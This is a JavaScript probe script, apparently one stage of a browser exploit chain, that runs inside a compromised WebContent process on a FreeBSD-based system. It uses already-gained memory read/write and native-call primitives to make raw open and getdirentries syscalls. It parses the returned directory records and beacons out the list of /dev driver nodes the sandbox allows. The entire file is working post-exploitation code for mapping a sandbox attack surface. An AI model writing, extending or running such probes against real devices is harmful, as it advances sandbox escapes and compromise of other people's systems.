// probe334 — enumerate /dev through the sandbox to see the actual whitelist.
// R0: open("/dev", O_RDONLY)
// R1: getdirentries(196)(fd, buf, 0x1000, &base)
// then parse FreeBSD dirent records: reclen u16@16, namlen u16@19, name@21
// and beacon the names. This tells us which driver nodes WebContent can reach.
globalThis.POC_ROUNDS = 2;
globalThis.POC_QUIET = false;
let P = 0, buf = 0, basep = 0, fd = -1, got = -2, e = -9;
function poc_prepare() {
  const s = '/dev'; P = malloc(16);
  for (let i = 0; i < s.length; i++) write8(P + i, s.charCodeAt(i));
  write8(P + s.length, 0);
  buf = malloc(0x2000);
  basep = malloc(8);
  for (let i = 0; i < 8; i++) write8(basep + i, 0);
  globalThis.PROBE_OUTPUTS = [];
}
function poc_run() {
  const t = native_context.targets, R = globalThis.POC_ROUND;
  if (R === 0) {
    return [
      { rax: 5, address: t.syscall_wrapper, args: [P, 0], tag: 'open_dev' },
      { address: t.errno_fn, args: [], tag: 'errno' }];
  }
  return [
    { rax: 196, address: t.syscall_wrapper, args: [fd, buf, 0x2000, basep], tag: 'getdents' },
    { address: t.errno_fn, args: [], tag: 'errno' }];
}
function poc_done() {
  const v = globalThis.POC_PREV, R = globalThis.POC_ROUND;
  if (R === 0) {
    if (v[1] !== null) fd = Number(BigInt.asIntN(64, v[1]));
    return false;
  }
  if (v[1] !== null) got = Number(BigInt.asIntN(64, v[1]));
  return true;
}
function poc_finish() {
  const names = [];
  try {
    if (got > 0 && got < 0x2000) {
      let off = 0;
      while (off + 21 <= got) {
        const b = read_memory(buf + off, 21, 'd');
        const reclen = b[16] | (b[17] << 8);
        const namlen = b[19] | (b[20] << 8);
        if (reclen < 21 || off + reclen > got) break;
        if (namlen > 0 && namlen < 128) {
          const nb = read_memory(buf + off + 21, namlen, 'n');
          let s = '';
          for (let i = 0; i < namlen; i++) s += String.fromCharCode(nb[i]);
          names.push(s);
        }
        off += reclen;
      }
    }
  } catch (x) {}
  beacon('P334', `fd=${fd}|got=${got}|n=${names.length}|${names.join(',')}`.slice(0, 700));
}
